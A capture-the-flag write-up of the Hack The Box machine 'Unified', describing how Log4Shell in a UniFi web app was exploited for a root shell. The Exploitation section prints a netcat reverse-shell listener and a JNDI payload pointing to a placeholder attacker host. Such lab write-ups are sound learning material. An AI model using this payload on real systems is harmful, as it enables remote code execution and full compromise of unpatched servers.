# Unified

## Room info
Platform: Hack The Box, Starting Point.
Tier: 3.
Category: Web (Log4Shell).
Difficulty: Very Easy.

## Summary
This box runs the Ubiquiti UniFi Network Application, a Java web service that uses a vulnerable version of the log4j logging library. I exploited the Log4Shell vulnerability (CVE-2021-44228) to get a reverse shell running as root.

## Reconnaissance
An nmap scan showed several open ports, including a web service on port 8443 running the UniFi Network Application over HTTPS.

## Enumeration
I opened the login page on port 8443 and checked the version information shown on the page. The version matched a release known to be vulnerable to Log4Shell, since it bundled an affected version of log4j.

## Exploitation
Log4Shell is triggered when a string containing a JNDI lookup is written to a log message and log4j resolves it. I set up a local LDAP listener to serve the malicious Java class, and a netcat listener to catch the reverse shell:
```
sudo nc -lvnp 9001
```
I sent a login request to the UniFi application with a crafted field containing a JNDI payload pointing to my attacker machine:
```
${jndi:ldap://<ATTACKER_IP>:1389/a}
```
When the application logged this value, it reached out to my LDAP server, loaded the malicious class, and executed the reverse shell command. This connected back to my netcat listener. Because the UniFi service runs as root, the shell I received was already root, so no privilege escalation was needed. I read the flag directly.

## Privilege Escalation
Not needed. The service that processed the exploit was already running as root.

## What I Learned
Log4Shell shows how a single vulnerable logging library can lead to full remote code execution when user-controlled input reaches a log statement. Services that run with high privileges turn an initial exploit directly into a full compromise, which is why running applications with the least privilege they need is important.

## Flag
Found and submitted on HTB platform.
